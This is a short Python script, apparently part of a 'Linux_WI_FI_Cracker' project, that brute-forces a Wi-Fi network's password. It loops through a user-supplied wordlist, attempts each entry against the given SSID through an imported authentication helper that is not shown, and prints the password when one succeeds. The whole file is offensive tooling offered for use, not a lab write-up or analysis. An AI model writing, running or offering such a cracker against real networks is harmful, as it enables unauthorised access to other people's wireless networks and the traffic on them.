import subprocess
import sys
import time
from Linux_WI_FI_Cracker.linux_auth_alg import linux_authenticate
from termcolor import colored

wordlist = input("wordlist file name: ")
ssid = input("network ssid/name: ")

with open(wordlist, "r", encoding="utf-8") as f:
    words = f.readlines()
    for word in words:
        password = word.strip()
        print(f"[ATTEMPT] PASS: {password}")
        if linux_authenticate(ssid, password):
            print(colored(f"[SUCCESSFUL] SSID's PASS: {password}", "red"))
            sys.exit(0)

print("attack completed but no password found.")